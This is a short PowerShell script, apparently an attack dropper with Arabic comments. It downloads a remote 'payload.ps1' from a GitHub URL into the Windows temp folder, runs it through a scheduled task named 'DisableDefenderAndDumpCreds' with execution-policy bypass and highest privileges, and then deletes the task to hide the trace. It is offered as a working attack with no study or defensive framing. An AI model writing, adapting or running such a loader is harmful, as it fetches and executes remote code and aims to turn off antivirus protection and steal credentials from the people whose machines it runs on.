# ------------------------------------------------------------
#  setup.ps1 – إنشاء مهمة مجدولة لتشغيل payload.ps1
# ------------------------------------------------------------
$PayloadURL = "https://github.com/Ath-coding/test/main/p.ps1"
$PayloadPath = "C:\Windows\Temp\payload.ps1"

# 1. تحميل payload.ps1
Invoke-WebRequest -Uri $PayloadURL -OutFile $PayloadPath

# 2. إنشاء المهمة المجدولة
$TaskName = "DisableDefenderAndDumpCreds"
schtasks /Create 
    /SC ONCE 
    /TN $TaskName 
    /TR "powershell.exe -ExecutionPolicy Bypass -File "$PayloadPath"" 
    /ST 00:00 
    /RL HIGHEST 
    /F

# 3. تشغيل المهمة فوراً
schtasks /Run /TN $TaskName

# 4. حذف المهمة بعد 5 ثوانٍ (لمنح الوقت للتنفيذ)
Start-Sleep -Seconds 5
schtasks /Delete /TN $TaskName /F
